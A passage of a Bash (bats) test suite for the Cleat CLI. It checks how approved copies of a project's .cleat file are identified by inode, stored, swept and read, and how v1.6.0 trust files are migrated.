case "$*" in *%i*) ;; *) exec "$REAL_STAT" "$@" ;; esac
case "$STYLE:$1" in gnu:-c|bsd:-f) ;; *) exit 1 ;; esac
b="$BIRTH"
if [ -z "$b" ]; then
  if [ "$STYLE" = gnu ]; then b=0; else b=-; fi
fi
printf '%s\n' "$2" | sed -e "s/%d/$DEV/g" -e "s/%i/$INO/g" -e "s/%\.9W/$b/g" -e "s/%W/${b%%.*}/g" -e "s/%\.9FB/$b/g" -e "s/%B/${b%%.*}/g"
STANDIN
  chmod +x "$TEST_TEMP/y3bin/stat"
  export Y3_STAT_MODE="$TEST_TEMP/y3.mode"
  sed 's/^set -euo pipefail$//' "$CLI" > "$TEST_TEMP/cli-src.sh"
}

# Whether a new process finds the approval of <project>.
_y3_next() {                             # <project>
  PATH="$TEST_TEMP/y3bin:$PATH" bash -c 'source "$1"; CLEAT_CONFIG_DIR="$2"; _cfg_has_copy "$3"' \
    x "$TEST_TEMP/cli-src.sh" "$CLEAT_CONFIG_DIR" "$1" > /dev/null 2>&1
}

# Approve <project> in a process of its own under the stand-in.
_y3_approve() {                          # <project>
  PATH="$TEST_TEMP/y3bin:$PATH" bash -c 'source "$1"; CLEAT_CONFIG_DIR="$2"; st="$(_cfg_stage "$3")" && printf "[caps]\ngit\n" > "$st/config" && _cfg_commit "$3" "$st"' \
    x "$TEST_TEMP/cli-src.sh" "$CLEAT_CONFIG_DIR" "$1" > /dev/null 2>&1
}

@test "approved copy: with no birth time the inode alone holds the approval in the next process, another inode reads as none" {
  local p="$TEST_TEMP/nobirth" style
  mkdir -p "$p"
  for style in gnu bsd; do
    rm -rf "$CLEAT_CONFIG_DIR/approved"
    _y3_standin "$style" 65 4243 ""
    run _y3_approve "$p"
    assert_success
    run cat "$CLEAT_CONFIG_DIR/approved/$(printf '%s' "$p" | _md5 | awk '{print $1}')/ino"
    assert_output "4243:"
    run _y3_next "$p"
    assert_success
    _y3_standin "$style" 65 4244 ""
    run _y3_next "$p"
    assert_failure
  done
}

@test "approved copy: a device number that changes between two starts keeps the approval" {
  local p="$TEST_TEMP/devmoves" style birth
  mkdir -p "$p"
  for style in gnu bsd; do
    for birth in "" "1796900000.300000000"; do
      rm -rf "$CLEAT_CONFIG_DIR/approved"
      _y3_standin "$style" 65 4245 "$birth"
      run _y3_approve "$p"
      assert_success
      _y3_standin "$style" 66 4245 "$birth"
      run _y3_next "$p"
      assert_success
    done
  done
}

# The identity is read by GNU stat and by BSD stat (a Mac). stat is a
# stand-in that knows only the forms this test gives it.
@test "approved copy: the identity of a folder reads by GNU and by BSD stat, a form with no birth time gives way" {
  _ID_MODE=gnu
  stat() {
    case "$_ID_MODE:$1:$2" in
      gnu:-c:%i:%.9W) printf '8:-\n' ;;
      gnu:-c:%i:%W) printf '8:1700000000\n' ;;
      bsd:-f:%i:%.9FB) printf '8:?\n' ;;
      bsd:-f:%i:%B) printf '8:1700000001\n' ;;
      none:-c:*) printf '8:0\n' ;;
      *) return 1 ;;
    esac
  }
  run _cfg_folder_id "$TEST_TEMP"
  assert_output "8:1700000000"
  _ID_MODE=bsd
  run _cfg_folder_id "$TEST_TEMP"
  assert_output "8:1700000001"
  _ID_MODE=none
  run _cfg_folder_id "$TEST_TEMP"
  assert_output "8:"
  _ID_MODE=broken
  run _cfg_folder_id "$TEST_TEMP"
  assert_output ""
}

# A stat that takes none of the four forms can still give the inode. The two
# stand-ins answer as the stat of busybox (Alpine Linux) and of chimerautils
# (Chimera Linux) do, on their output, in their words and by their status. The
# header of the fixture says where that was measured.
@test "approved copy: the identity is the inode alone where stat takes no form with a birth time" {
  local ino
  ino="$(_id_inode "$TEST_TEMP")"
  run printf '%s' "$ino"
  assert_output --regexp '^[0123456789]+$'
  stat_of_host busybox
  run _cfg_folder_id "$TEST_TEMP"
  assert_success
  assert_output "$ino:"
  stat_of_host chimera
  run _cfg_folder_id "$TEST_TEMP"
  assert_success
  assert_output "$ino:"
}

# The inode of <folder>, read by no stat.
_id_inode() {                            # <folder>
  ls -di "$1" | awk '{ print $1 }'
}

# The identity is that of the folder named and of no other: with the inode of
# the root or of the parent every project beside this one had the same. One of
# the two names holds a blank.
@test "approved copy: two folders have two identities where stat gives the inode alone, one folder keeps its own" {
  local one="$TEST_TEMP/first of two" two="$TEST_TEMP/second" host id
  mkdir -p "$one" "$two"
  for host in busybox chimera; do
    stat_of_host "$host"
    id="$(_cfg_folder_id "$one")"
    run printf '%s' "$id"
    assert_output --regexp '^[0123456789]+:$'
    run _cfg_folder_id "$two"
    assert_output --regexp '^[0123456789]+:$'
    refute_output "$id"
    run _cfg_folder_id "$one"
    assert_output "$id"
  done
}

# An answer with status 0 is an inode only when it is digits. The stand-in
# gives each other answer to the GNU way and the inode to the BSD way, then
# the other answer to both.
@test "approved copy: words in place of the inode alone count for nothing and the other way is still asked" {
  stat() {
    case "$1:$2" in
      -c:%i) printf '%s\n' "$_ID_WORDS" ;;
      -f:%i) printf '%s\n' "$_ID_BSD" ;;
      *) return 1 ;;
    esac
  }
  for _ID_WORDS in "inode" "" "4250 x" "-4250" "42.50" "4250:" $'77\n78'; do
    _ID_BSD=4250
    run _cfg_folder_id "$TEST_TEMP"
    assert_success
    assert_output "4250:"
    _ID_BSD="$_ID_WORDS"
    run _cfg_folder_id "$TEST_TEMP"
    assert_success
    assert_output ""
  done
}

# Digits from a stat that ends with a status that is not 0 are no answer: once
# from the GNU way alone, then from both.
@test "approved copy: digits with a failing status are no inode and the other way is still asked" {
  stat() {
    case "$1:$2" in
      -c:%i) printf '4260\n'; return 1 ;;
      -f:%i) printf '4261\n'; return "$_ID_BSD_RC" ;;
      *) return 1 ;;
    esac
  }
  _ID_BSD_RC=0
  run _cfg_folder_id "$TEST_TEMP"
  assert_success
  assert_output "4261:"
  _ID_BSD_RC=1
  run _cfg_folder_id "$TEST_TEMP"
  assert_success
  assert_output ""
}

# The starts of stat one identity costs, each with its arguments. A host whose
# stat gives an inode by one of the four forms is asked nothing more: once
# with GNU stat, three times on a Mac, four times with a GNU stat that knows
# no birth time. The inode alone is asked the GNU way first.
@test "approved copy: the inode alone costs no start of stat where a form gave the inode" {
  local c4 b4
  export STAT_LOG="$TEST_TEMP/stat.log"
  c4="$(printf '%s\n' '-c %i:%.9W' '-c %i:%W')"
  b4="$(printf '%s\n' '-f %i:%.9FB' '-f %i:%B')"
  _id_starts gnu
  assert_output '-c %i:%.9W'
  _id_starts mac
  assert_output "$c4"$'\n''-f %i:%.9FB'
  _id_starts gnu-old
  assert_output "$c4"$'\n'"$b4"
  _id_starts busybox
  assert_output "$c4"$'\n'"$b4"$'\n''-c %i'
  _id_starts chimera
  assert_output "$c4"$'\n'"$b4"$'\n''-c %i'$'\n''-f %i'
}

# The starts of one identity on <host>, as the output of the last run.
_id_starts() {                           # <host>
  stat_of_host "$1"
  : > "$STAT_LOG"
  run _cfg_folder_id "$TEST_TEMP"
  assert_output --partial ":"
  run cat "$STAT_LOG"
}

# The same two hosts under the real binary: the stand-in is the first stat on
# its PATH, every other tool is the host's own. The store is named by the path
# as Cleat takes it, with no link resolved: on a Mac the temp folder lies
# behind one.
@test "approved copy: cleat trust --yes approves a project where stat gives the inode alone, the next run finds it approved" {
  local p="$TEST_TEMP/inodeonly" host ino store
  use_docker_stub
  mkdir -p "$p" "$TEST_TEMP/statbin"
  printf '[caps]\ngit\n' > "$p/.cleat"
  STAT_REAL="$(command -v stat)"
  export STAT_REAL
  ln -s "$TEST_DIR/fixtures/stat_of_host" "$TEST_TEMP/statbin/stat"
  STANDIN_PATH="$TEST_TEMP/statbin:$PATH"
  ino="$(_id_inode "$p")"
  for host in busybox chimera; do
    export STAT_HOST="$host"
    export XDG_CONFIG_HOME="$TEST_TEMP/xdg-$host"
    run standin_cleat 60 trust --yes "$p"
    assert_success
    assert_output --partial "Trusted"
    store="$XDG_CONFIG_HOME/cleat/approved/$(printf '%s' "$(cd "$p" && pwd)" | _md5 | awk '{print $1}')"
    run cat "$store/ino"
    assert_output "$ino:"
    run cat "$store/config"
    assert_output "$(printf '[caps]\ngit')"
    run standin_cleat 60 trust --yes "$p"
    assert_success
    assert_output --partial "Nothing to approve. .cleat is as you approved it."
  done
}

# Y5 of the lead's rulings: the staging folders of an edit or an approval
# that was cut off are swept at the next approval, by their age against a
# bound far above any real one. A fresh one of a running edit stays. A link
# planted under the name is not followed.
@test "approved copy: old staging folders of a cut edit or approval are swept, a fresh one and a link stay" {
  local p="$TEST_TEMP/sweep" st root="$CLEAT_CONFIG_DIR/approved"
  mkdir -p "$p" "$root" "$TEST_TEMP/keepme"
  printf 'x\n' > "$TEST_TEMP/keepme/f"
  mkdir -p "$CLEAT_CONFIG_DIR/.edit.old111" "$root/.stage.old222" "$root/.old.abc.333" "$root/.stage.fresh4"
  printf 'n\n' > "$CLEAT_CONFIG_DIR/.edit.old111/notes"
  ln -s "$TEST_TEMP/keepme" "$root/.stage.link55"
  touch -t 202001010000 "$CLEAT_CONFIG_DIR/.edit.old111" "$root/.stage.old222" "$root/.old.abc.333"
  touch -h -t 202001010000 "$root/.stage.link55" 2>/dev/null || true
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  run _cfg_commit "$p" "$st"
  assert_success
  run test -e "$CLEAT_CONFIG_DIR/.edit.old111"
  assert_failure
  run test -e "$root/.stage.old222"
  assert_failure
  run test -e "$root/.old.abc.333"
  assert_failure
  run test -d "$root/.stage.fresh4"
  assert_success
  run test -L "$root/.stage.link55"
  assert_success
  run cat "$TEST_TEMP/keepme/f"
  assert_output "x"
}

# Y14 of the lead's rulings: the snapshot of a project's .cleat that a
# killed question left in the config folder is swept like the staging
# folders. A fresh one, a link under the name and a folder under it stay.
@test "approved copy: old snapshots a killed question left are swept, a fresh one, a link and a folder stay" {
  local p="$TEST_TEMP/sweep3" st cfg="$CLEAT_CONFIG_DIR"
  mkdir -p "$p" "$cfg/approved" "$TEST_TEMP/keep3" "$cfg/.snap.dir777"
  printf 'x\n' > "$TEST_TEMP/keep3/f"
  printf '[caps]\ndocker\n' > "$cfg/.snap.old111"
  printf '[caps]\ngit\n' > "$cfg/.snap.fresh2"
  ln -s "$TEST_TEMP/keep3/f" "$cfg/.snap.link33"
  touch -t 202001010000 "$cfg/.snap.old111" "$cfg/.snap.dir777"
  touch -h -t 202001010000 "$cfg/.snap.link33" 2>/dev/null || true
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  run _cfg_commit "$p" "$st"
  assert_success
  run test -e "$cfg/.snap.old111"
  assert_failure
  run test -f "$cfg/.snap.fresh2"
  assert_success
  run test -L "$cfg/.snap.link33"
  assert_success
  run cat "$TEST_TEMP/keep3/f"
  assert_output "x"
  run test -d "$cfg/.snap.dir777"
  assert_success
}

@test "approved copy: the age bound of the sweep is a constant a test sets" {
  local p="$TEST_TEMP/sweep2" st root="$CLEAT_CONFIG_DIR/approved"
  mkdir -p "$p" "$root/.stage.hour01"
  # Two hours old: under the bound it stays.
  touch -t "$(date -d '-2 hours' +%Y%m%d%H%M 2>/dev/null || date -v-2H +%Y%m%d%H%M)" "$root/.stage.hour01"
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  _cfg_commit "$p" "$st"
  run test -d "$root/.stage.hour01"
  assert_success
  _CFG_LEFTOVER_AGE_S=60
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  _cfg_commit "$p" "$st"
  run test -e "$root/.stage.hour01"
  assert_failure
}

@test "approved copy: the store's folders are 0700 and its files 0600" {
  local p="$TEST_TEMP/modes" st mode
  mkdir -p "$p"
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  _cfg_commit "$p" "$st"
  _cfg_dir "$p"
  for f in "$CLEAT_CONFIG_DIR/approved" "$_CFG_D"; do
    mode="$(stat -c %a "$f" 2>/dev/null || stat -f %Lp "$f")"
    run printf '%s' "$mode"
    assert_output "700"
  done
  for f in "$_CFG_D/path" "$_CFG_D/ino"; do
    mode="$(stat -c %a "$f" 2>/dev/null || stat -f %Lp "$f")"
    run printf '%s' "$mode"
    assert_output "600"
  done
}

# ── Every reader of the host reads the approved copy (C2 of round C) ───────
# For each reader: with an approved copy and a different file in the project
# the copy wins. With no approval nothing of the file is honoured.

@test "reader resolve_box_memory and resolve_box_cpus: the copy wins, no approval honours nothing" {
  local p="$TEST_TEMP/rres"
  mkdir -p "$p"
  _docker_vm_memory() { echo ""; }
  _daemon_ncpu() { echo 16; }
  printf '[resources]\nmemory = 4g\ncpus = 2\n' > "$p/.cleat"
  run resolve_box_memory "$p"
  assert_output "2g"
  run resolve_box_cpus "$p"
  assert_output ""
  approve_cleat "$p"
  printf '[resources]\nmemory = 8g\ncpus = 6\n' > "$p/.cleat"
  run resolve_box_memory "$p"
  assert_output "4g"
  run resolve_box_cpus "$p"
  assert_output "2"
}

@test "reader the config fingerprint: a box-written [resources] changes nothing until approved" {
  local p="$TEST_TEMP/rfp" h1 h2
  mkdir -p "$p"
  printf '[resources]\nmemory = 2g\ncpus = 1\n' > "$p/.cleat"
  approve_cleat "$p"
  ACTIVE_CAPS=()
  h1="$(compute_config_fingerprint "$p")"
  printf '[resources]\nmemory = 8g\ncpus = 4\n' > "$p/.cleat"
  h2="$(compute_config_fingerprint "$p")"
  run printf '%s' "$h2"
  assert_output "$h1"
  run _configured_box_memory "$p" main
  assert_output "2g"
  run _configured_box_cpus "$p" main
  assert_output "1"
  approve_cleat "$p"
  run compute_config_fingerprint "$p"
  refute_output "$h1"
}

@test "reader _build_setup_payload: the copy's [setup] is built, never the file's" {
  local p="$TEST_TEMP/rsetup"
  mkdir -p "$p"
  printf '[setup]\necho file-only\n' > "$p/.cleat"
  run _build_setup_payload "$p" main
  assert_output ""
  printf '[setup]\necho approved\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[setup]\necho rewritten\n' > "$p/.cleat"
  run _build_setup_payload "$p" main
  assert_output "echo approved"
}

@test "reader _fork_prune_excludes: the copy's excludes are pruned, never the file's" {
  local p="$TEST_TEMP/rfork" dst="$TEST_TEMP/rfork-copy"
  mkdir -p "$p/keep" "$p/drop" "$dst/keep" "$dst/drop"
  printf '[fork]\nexclude = keep\n' > "$p/.cleat"
  _fork_prune_excludes "$dst" "$p" main
  run test -d "$dst/keep"
  assert_success
  printf '[fork]\nexclude = drop\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[fork]\nexclude = keep\n' > "$p/.cleat"
  _fork_prune_excludes "$dst" "$p" main
  run test -d "$dst/keep"
  assert_success
  run test -e "$dst/drop"
  assert_failure
}

@test "reader cleat setup --show: the copy's payload is shown, never the file's" {
  local p="$TEST_TEMP/rshow"
  mkdir -p "$p"
  printf '[setup]\necho approved-line\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[setup]\necho box-line\n' > "$p/.cleat"
  resolve_project() { printf '%s\n' "$p"; }
  run cmd_setup --show
  assert_success
  assert_output --partial "echo approved-line"
  refute_output --partial "box-line"
  assert_output --partial ".cleat has changes that wait"
}

@test "reader cleat config --list: what is in force, then one line for what waits" {
  local p="$TEST_TEMP/rlist"
  mkdir -p "$p"
  printf '[caps]\ngit\n[resources]\nmemory = 3g\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n[resources]\nmemory = 8g\n' > "$p/.cleat"
  resolve_project() { printf '%s\n' "$p"; }
  run cmd_config --project --list
  assert_success
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "[✔] git"
  assert_output --partial "[·] docker"
  assert_output --partial "memory  3g"
  assert_output --partial ".cleat has changes you have not approved. cleat trust shows them."
}

@test "reader cleat config --list: with no approval nothing of the file shows as in force" {
  local p="$TEST_TEMP/rlist2"
  mkdir -p "$p"
  printf '[caps]\ndocker\n[resources]\nmemory = 8g\n' > "$p/.cleat"
  resolve_project() { printf '%s\n' "$p"; }
  run cmd_config --project --list
  assert_success
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "[·] docker"
  refute_output --partial "memory  8g"
  assert_output --partial ".cleat has changes you have not approved."
}

@test "reader the egress refusal: names the copy's box section, not the file's" {
  local p="$TEST_TEMP/rref"
  mkdir -p "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n[box.dev.caps]\ndocker\n' > "$p/.cleat"
  _BOX=dev
  _is_interactive() { return 1; }
  resolve_caps "$p" > /dev/null 2>&1
  run _egress_cap_refusal "$p" docker
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  refute_output --partial "for box dev"
  assert_output --partial "It is on in this project's .cleat. Turn it off:  cleat config --project --disable docker"
}

@test "reader the first-run packs: a setup approved only in the file ticks nothing" {
  local p="$TEST_TEMP/rpacks"
  mkdir -p "$p"
  printf '[setup]\necho hi\n' > "$p/.cleat"
  _egress_pretick_class_ok() { return 0; }
  run _egress_detect_packs "$p"
  refute_output --partial "apt-debian"
  approve_cleat "$p"
  run _egress_detect_packs "$p"
  assert_output --partial "apt-debian ticked"
}

# ── The upgrade from the trust file of v1.6.0 (B-12) ────────────────────────
# The trust file and the project files are made by the bin/cleat of the tag
# v1.6.0 itself, its trust verbs run under the stand-in, then this tip runs.
# The released binary is kept in the test tree, so a checkout without tags
# (a CI checkout of depth 1, a copy of the tree) runs these tests too:
# test/fixtures/released/cleat-v1.6.0.gz is `git show v1.6.0:bin/cleat`
# compressed (gzip -9n), so no guard that reads the scripts of the test tree
# takes it for one. Tag commit 102b5b1a57ba7979bf7e0505ee424aab36b888a0,
# sha256 of the binary 0202d43ccda0422be7a9a9c2b85d266f20650db58ebb3897dd46474af4692878.
_V160_FIXTURE="$PROJECT_ROOT/test/fixtures/released/cleat-v1.6.0.gz"
_V160_CKSUM="2194377067 1912820"

@test "upgrade: the fixture is the bin/cleat of the release v1.6.0, byte for byte" {
  gzip -dc "$_V160_FIXTURE" > "$TEST_TEMP/v160.bin"
  run cksum < "$TEST_TEMP/v160.bin"
  assert_output "$_V160_CKSUM"
  run grep -c '^VERSION="1.6.0"$' "$TEST_TEMP/v160.bin"
  assert_output "1"
}

# The config folder both run in. The released binary sits beside the test.
_up_setup() {
  CLEAT_CONFIG_DIR="$TEST_TEMP/xdg/cleat"
  CLEAT_GLOBAL_CONFIG="$CLEAT_CONFIG_DIR/config"
  CLEAT_TRUST_FILE="$CLEAT_CONFIG_DIR/trust"
  mkdir -p "$CLEAT_CONFIG_DIR" "$TEST_TEMP/v160"
  gzip -dc "$_V160_FIXTURE" > "$TEST_TEMP/v160/cleat"
  chmod +x "$TEST_TEMP/v160/cleat"
  unset CLEAT_TRUST_PROJECT
}

# The released CLI's own verb: trust or untrust, with its arguments.
_v160() {
  ( cd / && HOME="$HOME" XDG_CONFIG_HOME="$TEST_TEMP/xdg" PATH="$MOCK_BIN:$PATH" \
      _portable_timeout 60 "$TEST_TEMP/v160/cleat" "$@" ) > "$TEST_TEMP/v160.out" 2>&1
}

@test "upgrade: a project of the default box trusted by v1.6.0 carries over with no question" {
  _up_setup
  local p="$TEST_TEMP/up1"
  mkdir -p "$p"
  printf '# mine\n[caps]\ngit\n[setup]\necho hi\n' > "$p/.cleat"
  _v160 trust "$p"
  run grep -c "$p" "$CLEAT_TRUST_FILE"
  assert_output "1"
  _person
  run resolve_caps "$p" < /dev/null
  assert_success
  assert_output ""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active git
  assert_success
  assert_equal "$_SETUP_TRUSTED" 1
  run test -e "$CLEAT_TRUST_FILE"
  assert_failure
  run test -f "$CLEAT_TRUST_FILE.migrated"
  assert_success
}

@test "upgrade: a row whose file changed since asks as a changed file, nothing of it is carried" {
  _up_setup
  local p="$TEST_TEMP/up2"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  _v160 trust "$p"
  printf '[caps]\ngit\ndocker\n' > "$p/.cleat"
  _person
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "changed since you approved it"
  assert_output --partial "    Added           docker (breaks isolation), git"
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active git
  assert_failure
  run cap_is_active docker
  assert_failure
}

@test "upgrade: [setup] approved by v1.6.0 carries, one never approved does not" {
  _up_setup
  local a="$TEST_TEMP/up3a" b="$TEST_TEMP/up3b"
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\n[setup]\necho a\n' > "$a/.cleat"
  _v160 trust "$a"
  printf '[caps]\ngit\n' > "$b/.cleat"
  _v160 trust "$b"
  printf '[caps]\ngit\n[setup]\necho b\n' > "$b/.cleat"
  _cfg_migrate
  run _cfg_store_setup "$a"
  assert_output "$(_setup_payload_hash "echo a")"
  run _read_setup_from_file "$(_project_caps_file "$b")"
  assert_output ""
  run _read_caps_from_file "$(_project_caps_file "$b")"
  assert_output "git"
}

@test "upgrade: a named box's row carries its own section, never the bare one" {
  _up_setup
  local p="$TEST_TEMP/up4"
  mkdir -p "$p"
  printf '[caps]\ndocker\n[box.dev.caps]\ngit\n' > "$p/.cleat"
  _v160 trust "$p" dev
  printf '[caps]\ndocker\n' > "$TEST_TEMP/up4b.cleat"
  mkdir -p "$TEST_TEMP/up4b"
  cp "$TEST_TEMP/up4b.cleat" "$TEST_TEMP/up4b/.cleat"
  _v160 trust "$TEST_TEMP/up4b" dev
  _cfg_migrate
  run _copy_of "$p"
  assert_output "$(printf '[box.dev.caps]\ngit')"
  # A box that read the bare section under v1.6.0 carries nothing of it.
  run _copy_of "$TEST_TEMP/up4b"
  assert_output ""
}

@test "upgrade: a box section and the default box trusted by v1.6.0 both carry" {
  _up_setup
  local p="$TEST_TEMP/up5"
  mkdir -p "$p"
  printf '[caps]\ngit\n[box.dev.caps]\ndocker\n[box.dev.setup]\nmake\n' > "$p/.cleat"
  _v160 trust "$p"
  _v160 trust "$p" dev
  _cfg_migrate
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit\n[box.dev.caps]\ndocker\n[box.dev.setup]\nmake')"
  run _cfg_store_setup "$p"
  assert_output "$(_setup_payload_hash "make")"
}

# Y2 of the lead's rulings: the upgrade never widens a box. v1.6.0 approved
# the bare caps for the default box alone. A box with a section of its own
# that no row of it matched would inherit them from the copy.
@test "upgrade: a box section left empty by the file stays empty, the box never inherits the default box's caps" {
  _up_setup
  local p="$TEST_TEMP/up5e"
  mkdir -p "$p"
  printf '[caps]\ndocker\n[box.dev.caps]\n' > "$p/.cleat"
  _v160 trust "$p"
  _cfg_migrate
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ndocker\n[box.dev.caps]')"
  _is_interactive() { return 1; }
  _BOX=dev
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active docker
  assert_failure
  _BOX=main
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active docker
  assert_success
}

# Y13 of the lead's rulings, from files of the released CLI: after the
# upgrade emptied a narrowed box's section (Y2), a start of the default box
# is told nothing, since nothing of it changed. The box whose section waits
# is asked at a terminal and warned off one.
@test "upgrade: a start of a box is told only what changes for that box (Y13)" {
  _up_setup
  local p="$TEST_TEMP/y13"
  mkdir -p "$p"
  printf '[caps]\ngit\n[setup]\necho main\n[box.work.caps]\ndocker\n[box.work.setup]\necho work\n' > "$p/.cleat"
  _v160 trust "$p"
  _cfg_migrate
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit\n[setup]\necho main\n[box.work.caps]\n[box.work.setup]')"
  # The default box, off a terminal and at one: no warning and no question.
  _is_interactive() { return 1; }
  _BOX=main
  run resolve_caps "$p" < /dev/null
  assert_success
  assert_output ""
  _person
  _CFG_DONE=""
  run resolve_caps "$p" <<< "y"
  assert_success
  assert_output ""
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active git
  assert_success
  assert_equal "$_SETUP_TRUSTED" 1
  # The box whose section waits: warned off a terminal with what it would
  # get, asked at one with everything that changed.
  _is_interactive() { return 1; }
  _BOX=work
  _CFG_DONE=""
  run resolve_caps "$p" < /dev/null
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "! Not applied from .cleat, no terminal to ask: docker, setup"
  _person
  _CFG_DONE=""
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "  ▸ This project's .cleat changed since you approved it, its boxes also get docker"
  assert_output --partial "    Box work"
  assert_output --partial "    Added           docker (breaks isolation)"
  assert_output --partial "    Apply the changes? [y/N]"
  # The no is remembered: the default box is still told nothing.
  _BOX=main
  _CFG_DONE=""
  run resolve_caps "$p" <<< "y"
  assert_output ""
  unset _BOX
}

# Y13 for a change of one box's section only in a file approved whole: the
# other box is told nothing, cleat trust shows the change.
@test "question: a change of a named box's section asks only at that box's start, cleat trust shows it" {
  local p="$TEST_TEMP/y13b"
  mkdir -p "$p"
  printf '[caps]\ngit\n[box.ci.caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\n[box.ci.caps]\ngit\nssh\n' > "$p/.cleat"
  _person
  _BOX=main
  run resolve_caps "$p" <<< "y"
  assert_output ""
  _BOX=ci
  _CFG_DONE=""
  run resolve_caps "$p" <<< "n"
  assert_output --partial "Apply the changes?"
  _BOX=main
  run cmd_trust "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    Box ci"
  assert_output --partial "    Added           ssh"
  unset _BOX
}

@test "upgrade: a box whose own section no row matched gets nothing until it is asked" {
  _up_setup
  local p="$TEST_TEMP/up5f"
  mkdir -p "$p"
  printf '[caps]\ndocker\ngit\n[box.dev.caps]\ngit\n[box.dev.setup]\nmake\n[setup]\necho hi\n' > "$p/.cleat"
  _v160 trust "$p"
  _cfg_migrate
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ndocker\ngit\n[setup]\necho hi\n[box.dev.caps]\n[box.dev.setup]')"
  # Off a terminal box dev runs with no project capability and no setup.
  _is_interactive() { return 1; }
  _BOX=dev
  run resolve_caps "$p" < /dev/null
  assert_output --partial "Not applied from .cleat"
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active docker
  assert_failure
  run cap_is_active git
  assert_failure
  assert_equal "$_SETUP_DECLARED" 0
  # At a terminal it is asked.
  _person
  _CFG_DONE=""
  run resolve_caps "$p" <<< "n"
  assert_output --partial "Apply the changes?"
  unset _BOX
}

@test "upgrade: [resources] and fork excludes carry as they stood, said once" {
  _up_setup
  local p="$TEST_TEMP/up6"
  mkdir -p "$p"
  printf '[caps]\ngit\n[resources]\nmemory = 6g\n[fork]\nexclude = dist\nexclude = out\n' > "$p/.cleat"
  _v160 trust "$p"
  _person
  run resolve_caps "$p" < /dev/null
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "  ▸ Carried over: memory 6g, 2 fork excludes. A change of them now asks first."
  _CFG_DONE=""
  run resolve_caps "$p" < /dev/null
  assert_output ""
  run resolve_box_memory "$p"
  assert_output "6g"
}

@test "upgrade: a project v1.6.0 untrusted carries nothing, a folder that is gone is skipped" {
  _up_setup
  local a="$TEST_TEMP/up7a" b="$TEST_TEMP/up7b"
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\ngit\n' > "$b/.cleat"
  _v160 trust "$a"
  _v160 untrust "$a"
  _v160 trust "$b"
  mv "$b" "$b.gone"
  _cfg_migrate
  run _project_caps_file "$a"
  assert_output "/dev/null/cleat-no-approval"
  mv "$b.gone" "$b"
  run _cfg_has_copy "$b"
  assert_failure
  run test -f "$CLEAT_TRUST_FILE.migrated"
  assert_success
}

@test "upgrade: it runs once, a second run does nothing and cleat untrust holds" {
  _up_setup
  local a="$TEST_TEMP/up8a" b="$TEST_TEMP/up8b" before
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\nssh\n' > "$b/.cleat"
  _v160 trust "$a"
  _v160 trust "$b"
  _cfg_migrate
  before="$(cd "$CLEAT_CONFIG_DIR/approved" && ls -R)"
  _cfg_migrate
  run bash -c 'cd "$1" && ls -R' _ "$CLEAT_CONFIG_DIR/approved"
  assert_output "$before"
  cmd_untrust "$b" > /dev/null
  _cfg_migrate
  run _project_caps_file "$b"
  assert_output "/dev/null/cleat-no-approval"
  run _copy_of "$a"
  assert_output "$(printf '[caps]\ngit')"
}

@test "upgrade: ended between two projects, the next run finishes and nothing is lost or doubled" {
  _up_setup
  local a="$TEST_TEMP/up9a" b="$TEST_TEMP/up9b" c="$TEST_TEMP/up9c"
  mkdir -p "$a" "$b" "$c"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\nssh\n' > "$b/.cleat"
  printf '[caps]\nenv\n' > "$c/.cleat"
  _v160 trust "$a"
  _v160 trust "$b"
  _v160 trust "$c"
  # The stand-in ends the process after the first project: a process of its
  # own, whose lock is left behind with a pid that is gone.
  sed 's/^set -euo pipefail$//' "$CLI" > "$TEST_TEMP/cli-src.sh"
  CLEAT_CONFIG_DIR="$CLEAT_CONFIG_DIR" CLEAT_TRUST_FILE="$CLEAT_TRUST_FILE" \
    bash -c 'source "$1"; CLEAT_CONFIG_DIR="$2"; CLEAT_TRUST_FILE="$3"; _cfg_migrate_between() { exit 0; }; _cfg_migrate' \
    x "$TEST_TEMP/cli-src.sh" "$CLEAT_CONFIG_DIR" "$CLEAT_TRUST_FILE" > /dev/null 2>&1 || true
